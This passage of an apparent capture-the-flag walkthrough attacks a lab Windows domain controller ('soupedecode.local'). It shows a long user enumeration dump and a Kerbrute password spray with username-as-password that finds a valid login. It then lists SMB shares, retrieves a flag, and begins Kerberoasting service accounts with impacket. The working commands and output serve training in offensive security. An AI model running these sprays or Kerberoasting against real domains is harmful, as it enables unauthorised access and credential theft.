SMB         10.201.15.38    445    DC01             1957: SOUPEDECODE\feli885 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1958: SOUPEDECODE\hvictor886 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1959: SOUPEDECODE\ecody887 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1960: SOUPEDECODE\fyara888 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1961: SOUPEDECODE\mdaisy889 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1962: SOUPEDECODE\bursula890 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1963: SOUPEDECODE\cdavid891 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1964: SOUPEDECODE\lharper892 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1965: SOUPEDECODE\khannah893 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1966: SOUPEDECODE\tquincy894 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1967: SOUPEDECODE\spaul895 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1968: SOUPEDECODE\iuma896 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1969: SOUPEDECODE\sxenia897 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1970: SOUPEDECODE\ddavid898 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1971: SOUPEDECODE\bliam899 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1972: SOUPEDECODE\wcolin900 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1973: SOUPEDECODE\lvictor901 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1974: SOUPEDECODE\zwendy902 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1975: SOUPEDECODE\ceric903 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1976: SOUPEDECODE\jxenia904 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1977: SOUPEDECODE\ohenry905 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1978: SOUPEDECODE\ehelen906 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1979: SOUPEDECODE\cnora907 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1980: SOUPEDECODE\wtina908 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1981: SOUPEDECODE\stina909 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1982: SOUPEDECODE\ereed910 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1983: SOUPEDECODE\qvictor911 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1984: SOUPEDECODE\apaul912 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1985: SOUPEDECODE\ccharlie913 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1986: SOUPEDECODE\gnoah914 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1987: SOUPEDECODE\uyvonne915 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1988: SOUPEDECODE\dfiona916 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1989: SOUPEDECODE\xtom918 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1990: SOUPEDECODE\agloria919 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1991: SOUPEDECODE\urose920 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1992: SOUPEDECODE\lzach922 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1993: SOUPEDECODE\xkylie923 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1994: SOUPEDECODE\mquinton924 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1995: SOUPEDECODE\lfiona925 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1996: SOUPEDECODE\yfrank928 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1997: SOUPEDECODE\vkevin929 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1998: SOUPEDECODE\iyusuf930 (SidTypeUser)
SMB         10.201.15.38    445    DC01             1999: SOUPEDECODE\ifrank931 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2000: SOUPEDECODE\pyara932 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2001: SOUPEDECODE\bolivia933 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2002: SOUPEDECODE\tgrace934 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2003: SOUPEDECODE\orose935 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2004: SOUPEDECODE\hzach936 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2005: SOUPEDECODE\folivia937 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2006: SOUPEDECODE\mbob938 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2007: SOUPEDECODE\kaiden939 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2008: SOUPEDECODE\rtara940 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2009: SOUPEDECODE\vquincy941 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2010: SOUPEDECODE\mnora942 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2011: SOUPEDECODE\fwyatt943 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2012: SOUPEDECODE\ryvonne944 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2013: SOUPEDECODE\uquincy945 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2014: SOUPEDECODE\avera946 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2015: SOUPEDECODE\xbella947 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2016: SOUPEDECODE\brose948 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2017: SOUPEDECODE\oquinton949 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2018: SOUPEDECODE\iuma950 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2019: SOUPEDECODE\squincy951 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2020: SOUPEDECODE\qursula952 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2021: SOUPEDECODE\akevin953 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2022: SOUPEDECODE\yquinn954 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2023: SOUPEDECODE\padam955 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2024: SOUPEDECODE\pgrace956 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2025: SOUPEDECODE\egloria957 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2026: SOUPEDECODE\asean958 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2027: SOUPEDECODE\zmegan959 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2028: SOUPEDECODE\syusuf960 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2029: SOUPEDECODE\tfaith961 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2030: SOUPEDECODE\nquinn962 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2031: SOUPEDECODE\ijohn963 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2032: SOUPEDECODE\reva964 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2033: SOUPEDECODE\kethan965 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2034: SOUPEDECODE\slaura966 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2035: SOUPEDECODE\solivia967 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2036: SOUPEDECODE\ijake968 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2037: SOUPEDECODE\mmark969 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2038: SOUPEDECODE\vfiona970 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2039: SOUPEDECODE\fhannah971 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2040: SOUPEDECODE\rrachel972 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2041: SOUPEDECODE\aoliver973 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2042: SOUPEDECODE\talice974 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2043: SOUPEDECODE\irita976 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2044: SOUPEDECODE\njudy977 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2045: SOUPEDECODE\rtina979 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2046: SOUPEDECODE\ivictor980 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2047: SOUPEDECODE\sisaac981 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2048: SOUPEDECODE\yoliver982 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2049: SOUPEDECODE\dbella983 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2050: SOUPEDECODE\vdaisy984 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2051: SOUPEDECODE\jethan986 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2052: SOUPEDECODE\ojake987 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2053: SOUPEDECODE\tgrace989 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2054: SOUPEDECODE\uquinn990 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2055: SOUPEDECODE\xursula991 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2056: SOUPEDECODE\ojudy992 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2057: SOUPEDECODE\lhelen993 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2058: SOUPEDECODE\cbianca994 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2059: SOUPEDECODE\hbella995 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2060: SOUPEDECODE\llila996 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2061: SOUPEDECODE\fgloria997 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2062: SOUPEDECODE\fjudy998 (SidTypeUser)
SMB         10.201.15.38    445    DC01             2063: SOUPEDECODE\WebServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2064: SOUPEDECODE\DatabaseServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2065: SOUPEDECODE\FileServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2066: SOUPEDECODE\MailServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2067: SOUPEDECODE\BackupServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2068: SOUPEDECODE\ApplicationServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2069: SOUPEDECODE\PrintServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2070: SOUPEDECODE\ProxyServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2071: SOUPEDECODE\MonitoringServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2072: SOUPEDECODE\CitrixServer$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2073: SOUPEDECODE\PC-1$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2074: SOUPEDECODE\PC-2$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2075: SOUPEDECODE\PC-3$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2076: SOUPEDECODE\PC-4$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2077: SOUPEDECODE\PC-5$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2078: SOUPEDECODE\PC-6$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2079: SOUPEDECODE\PC-7$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2080: SOUPEDECODE\PC-8$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2081: SOUPEDECODE\PC-9$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2082: SOUPEDECODE\PC-10$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2083: SOUPEDECODE\PC-11$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2084: SOUPEDECODE\PC-12$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2085: SOUPEDECODE\PC-13$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2086: SOUPEDECODE\PC-14$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2087: SOUPEDECODE\PC-15$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2088: SOUPEDECODE\PC-16$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2089: SOUPEDECODE\PC-17$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2090: SOUPEDECODE\PC-18$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2091: SOUPEDECODE\PC-19$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2092: SOUPEDECODE\PC-20$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2093: SOUPEDECODE\PC-21$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2094: SOUPEDECODE\PC-22$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2095: SOUPEDECODE\PC-23$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2096: SOUPEDECODE\PC-24$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2097: SOUPEDECODE\PC-25$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2098: SOUPEDECODE\PC-26$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2099: SOUPEDECODE\PC-27$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2100: SOUPEDECODE\PC-28$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2101: SOUPEDECODE\PC-29$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2102: SOUPEDECODE\PC-30$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2103: SOUPEDECODE\PC-31$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2104: SOUPEDECODE\PC-32$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2105: SOUPEDECODE\PC-33$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2106: SOUPEDECODE\PC-34$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2107: SOUPEDECODE\PC-35$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2108: SOUPEDECODE\PC-36$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2109: SOUPEDECODE\PC-37$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2110: SOUPEDECODE\PC-38$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2111: SOUPEDECODE\PC-39$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2112: SOUPEDECODE\PC-40$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2113: SOUPEDECODE\PC-41$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2114: SOUPEDECODE\PC-42$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2115: SOUPEDECODE\PC-43$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2116: SOUPEDECODE\PC-44$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2117: SOUPEDECODE\PC-45$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2118: SOUPEDECODE\PC-46$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2119: SOUPEDECODE\PC-47$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2120: SOUPEDECODE\PC-48$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2121: SOUPEDECODE\PC-49$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2122: SOUPEDECODE\PC-50$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2123: SOUPEDECODE\PC-51$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2124: SOUPEDECODE\PC-52$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2125: SOUPEDECODE\PC-53$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2126: SOUPEDECODE\PC-54$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2127: SOUPEDECODE\PC-55$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2128: SOUPEDECODE\PC-56$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2129: SOUPEDECODE\PC-57$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2130: SOUPEDECODE\PC-58$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2131: SOUPEDECODE\PC-59$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2132: SOUPEDECODE\PC-60$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2133: SOUPEDECODE\PC-61$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2134: SOUPEDECODE\PC-62$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2135: SOUPEDECODE\PC-63$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2136: SOUPEDECODE\PC-64$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2137: SOUPEDECODE\PC-65$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2138: SOUPEDECODE\PC-66$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2139: SOUPEDECODE\PC-67$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2140: SOUPEDECODE\PC-68$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2141: SOUPEDECODE\PC-69$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2142: SOUPEDECODE\PC-70$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2143: SOUPEDECODE\PC-71$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2144: SOUPEDECODE\PC-72$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2145: SOUPEDECODE\PC-73$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2146: SOUPEDECODE\PC-74$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2147: SOUPEDECODE\PC-75$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2148: SOUPEDECODE\PC-76$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2149: SOUPEDECODE\PC-77$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2150: SOUPEDECODE\PC-78$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2151: SOUPEDECODE\PC-79$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2152: SOUPEDECODE\PC-80$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2153: SOUPEDECODE\PC-81$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2154: SOUPEDECODE\PC-82$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2155: SOUPEDECODE\PC-83$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2156: SOUPEDECODE\PC-84$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2157: SOUPEDECODE\PC-85$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2158: SOUPEDECODE\PC-86$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2159: SOUPEDECODE\PC-87$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2160: SOUPEDECODE\PC-88$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2161: SOUPEDECODE\PC-89$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2162: SOUPEDECODE\PC-90$ (SidTypeUser)
SMB         10.201.15.38    445    DC01             2163: SOUPEDECODE\firewall_svc (SidTypeUser)
SMB         10.201.15.38    445    DC01             2164: SOUPEDECODE\backup_svc (SidTypeUser)
SMB         10.201.15.38    445    DC01             2165: SOUPEDECODE\web_svc (SidTypeUser)
SMB         10.201.15.38    445    DC01             2166: SOUPEDECODE\monitoring_svc (SidTypeUser)
SMB         10.201.15.38    445    DC01             2168: SOUPEDECODE\admin (SidTypeUser)

```

## PasswordSpray

### Kerbrute

We found users now create alist and do password spray

```txt
./kerbrute passwordspray --user-as-pass --dc 10.201.15.38 -d soupedecode.local ~/thm/soupedecode/name.txt
```

```txt
┌──(kali㉿kali)-[~/tools]
└─$ ./kerbrute passwordspray --user-as-pass --dc 10.201.15.38 -d soupedecode.local ~/thm/soupedecode/name.txt


    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 10/26/25 - Ronnie Flathers @ropnop

2025/10/26 15:14:16 >  Using KDC(s):
2025/10/26 15:14:16 >   10.201.15.38:88

2025/10/26 15:14:19 >  [+] VALID LOGIN:  ybob317@soupedecode.local:ybob317

```

Found a user ybob317:ybob317

```txt
┌──(kali㉿kali)-[~/tools]
└─$ nxc smb soupedecode.local -u 'ybob317' -p 'ybob317'
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False)
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\ybob317:ybob317
```

### New SMB share User Acess

```txt
┌──(kali㉿kali)-[~/tools]
└─$ nxc smb soupedecode.local -u 'ybob317' -p 'ybob317' --shares 
SMB         10.201.15.38    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:SOUPEDECODE.LOCAL) (signing:True) (SMBv1:False) 
SMB         10.201.15.38    445    DC01             [+] SOUPEDECODE.LOCAL\ybob317:ybob317 
SMB         10.201.15.38    445    DC01             [*] Enumerated shares
SMB         10.201.15.38    445    DC01             Share           Permissions     Remark
SMB         10.201.15.38    445    DC01             -----           -----------     ------
SMB         10.201.15.38    445    DC01             ADMIN$                          Remote Admin
SMB         10.201.15.38    445    DC01             backup                          
SMB         10.201.15.38    445    DC01             C$                              Default share
SMB         10.201.15.38    445    DC01             IPC$            READ            Remote IPC
SMB         10.201.15.38    445    DC01             NETLOGON        READ            Logon server share 
SMB         10.201.15.38    445    DC01             SYSVOL          READ            Logon server share 
SMB         10.201.15.38    445    DC01             Users           READ            
```

# User.txt

```txt
┌──(kali㉿kali)-[~/tools]
└─$ smbclient //soupedecode.local/Users -U 'ybob317%ybob317'  
Try "help" to get a list of possible commands.
smb: \> ls
  .                                  DR        0  Thu Jul  4 18:48:22 2024
  ..                                DHS        0  Sun Oct 26 14:21:04 2025
  admin                               D        0  Thu Jul  4 18:49:01 2024
  Administrator                       D        0  Sun Oct 26 14:30:44 2025
  All Users                       DHSrn        0  Sat May  8 04:26:16 2021
  Default                           DHR        0  Sat Jun 15 22:51:08 2024
  Default User                    DHSrn        0  Sat May  8 04:26:16 2021
  desktop.ini                       AHS      174  Sat May  8 04:14:03 2021
  Public                             DR        0  Sat Jun 15 13:54:32 2024
  ybob317                             D        0  Mon Jun 17 13:24:32 2024

                12942591 blocks of size 4096. 10716207 blocks available
smb: \> cd admin
smb: \admin\> ls
NT_STATUS_ACCESS_DENIED listing \admin\*
smb: \admin\> cd ../Administrator
smb: \Administrator\> ls
NT_STATUS_ACCESS_DENIED listing \Administrator\*
smb: \Administrator\> cd ../All Users
cd \All\: NT_STATUS_OBJECT_NAME_NOT_FOUND
smb: \Administrator\> cd ../ybob317 
smb: \ybob317\> ls
  .                                   D        0  Mon Jun 17 13:24:32 2024
  ..                                 DR        0  Thu Jul  4 18:48:22 2024
  3D Objects                         DR        0  Mon Jun 17 13:24:32 2024
  AppData                            DH        0  Mon Jun 17 13:24:30 2024
  Application Data                DHSrn        0  Mon Jun 17 13:24:30 2024
  Contacts                           DR        0  Mon Jun 17 13:24:32 2024
  Cookies                         DHSrn        0  Mon Jun 17 13:24:30 2024
  Desktop                            DR        0  Fri Jul 25 13:51:44 2025
  Documents                          DR        0  Mon Jun 17 13:24:32 2024
  Downloads                          DR        0  Mon Jun 17 13:24:32 2024
  Favorites                          DR        0  Mon Jun 17 13:24:32 2024
  Links                              DR        0  Mon Jun 17 13:24:32 2024
  Local Settings                  DHSrn        0  Mon Jun 17 13:24:30 2024
  Music                              DR        0  Mon Jun 17 13:24:32 2024
  My Documents                    DHSrn        0  Mon Jun 17 13:24:30 2024
  NetHood                         DHSrn        0  Mon Jun 17 13:24:30 2024
  NTUSER.DAT                        AHn   262144  Sun Oct 26 14:51:08 2025
  ntuser.dat.LOG1                   AHS    81920  Mon Jun 17 13:24:29 2024
  ntuser.dat.LOG2                   AHS        0  Mon Jun 17 13:24:29 2024
  NTUSER.DAT{3e6aec0f-2b8b-11ef-bb89-080027df5733}.TM.blf    AHS    65536  Mon Jun 17 13:24:54 2024
  NTUSER.DAT{3e6aec0f-2b8b-11ef-bb89-080027df5733}.TMContainer00000000000000000001.regtrans-ms    AHS   524288  Mon Jun 17 13:24:29 2024
  NTUSER.DAT{3e6aec0f-2b8b-11ef-bb89-080027df5733}.TMContainer00000000000000000002.regtrans-ms    AHS   524288  Mon Jun 17 13:24:29 2024
  ntuser.ini                        AHS       20  Mon Jun 17 13:24:30 2024
  Pictures                           DR        0  Mon Jun 17 13:24:32 2024
  Recent                          DHSrn        0  Mon Jun 17 13:24:30 2024
  Saved Games                        DR        0  Mon Jun 17 13:24:32 2024
  Searches                           DR        0  Mon Jun 17 13:24:32 2024
  SendTo                          DHSrn        0  Mon Jun 17 13:24:30 2024
  Start Menu                      DHSrn        0  Mon Jun 17 13:24:30 2024
  Templates                       DHSrn        0  Mon Jun 17 13:24:30 2024
  Videos                             DR        0  Mon Jun 17 13:24:32 2024

                12942591 blocks of size 4096. 10716191 blocks available
smb: \ybob317\> cd Desktop
smb: \ybob317\Desktop\> ls
  .                                  DR        0  Fri Jul 25 13:51:44 2025
  ..                                  D        0  Mon Jun 17 13:24:32 2024
  desktop.ini                       AHS      282  Mon Jun 17 13:24:32 2024
  user.txt                            A       33  Fri Jul 25 13:51:44 2025

                12942591 blocks of size 4096. 10715919 blocks available
smb: \ybob317\Desktop\> cat user.txt
cat: command not found
smb: \ybob317\Desktop\> type user.txt
type: command not found
smb: \ybob317\Desktop\> get user.txt
getting file \ybob317\Desktop\user.txt of size 33 as user.txt (0.0 KiloBytes/sec) (average 0.0 KiloBytes/sec)
smb: \ybob317\Desktop\> 

```

# Privilage Escalation

/powershell history

```txt
ppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

```txt
zhoq;i
whoami
logoff
```

Tested against usernames not successfull

```txt
┌──(kali㉿kali)-[~/tools]
└─$ ./kerbrute passwordspray -d soupedecode.local --dc 10.201.15.38 ~/thm/soupedecode/name.txt 'zhoq;i'

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 10/26/25 - Ronnie Flathers @ropnop

2025/10/26 15:47:42 >  Using KDC(s):
2025/10/26 15:47:42 >   10.201.15.38:88

2025/10/26 15:48:48 >  Done! Tested 1089 logins (0 successes) in 66.004 seconds
```

Not found

## Impacket-GetUserSPN -request

Kerbrost the service account for kerbros hash, any autheticate user can try geting kerbros hash of service accounts

### Get the Accounts

```txt
impacket-GetUserSPNs -dc-ip 10.201.15.38 soupedecode.local/ybob317:ybob317
```

```txt
──(kali㉿kali)-[~/thm/soupedecode]
└─$ impacket-GetUserSPNs -dc-ip 10.201.15.38 soupedecode.local/ybob317:ybob317

Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName    Name            MemberOf  PasswordLastSet             LastLogon  Delegation 
----------------------  --------------  --------  --------------------------  ---------  ----------
FTP/FileServer          file_svc                  2024-06-17 13:32:23.726085  <never>               
FW/ProxyServer          firewall_svc              2024-06-17 13:28:32.710125  <never>               
HTTP/BackupServer       backup_svc                2024-06-17 13:28:49.476511  <never>               
HTTP/WebServer          web_svc                   2024-06-17 13:29:04.569417  <never>               
HTTPS/MonitoringServer  monitoring_svc            2024-06-17 13:29:18.511871  <never>  
```

### Request Kerbros Hash  using -request

```txt
impacket-GetUserSPNs -dc-ip 10.201.15.38 soupedecode.local/ybob317:ybob317 -request
```

```txt
┌──(kali㉿kali)-[~/thm/soupedecode]
└─$ impacket-GetUserSPNs -dc-ip 10.201.15.38 soupedecode.local/ybob317:ybob317 -request

Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName    Name            MemberOf  PasswordLastSet             LastLogon  Delegation 
----------------------  --------------  --------  --------------------------  ---------  ----------
FTP/FileServer          file_svc                  2024-06-17 13:32:23.726085  <never>               
FW/ProxyServer          firewall_svc              2024-06-17 13:28:32.710125  <never>               
HTTP/BackupServer       backup_svc                2024-06-17 13:28:49.476511  <never>               
HTTP/WebServer          web_svc                   2024-06-17 13:29:04.569417  <never>               
HTTPS/MonitoringServer  monitoring_svc            2024-06-17 13:29:18.511871  <never>               



[-] CCache file is not found. Skipping...
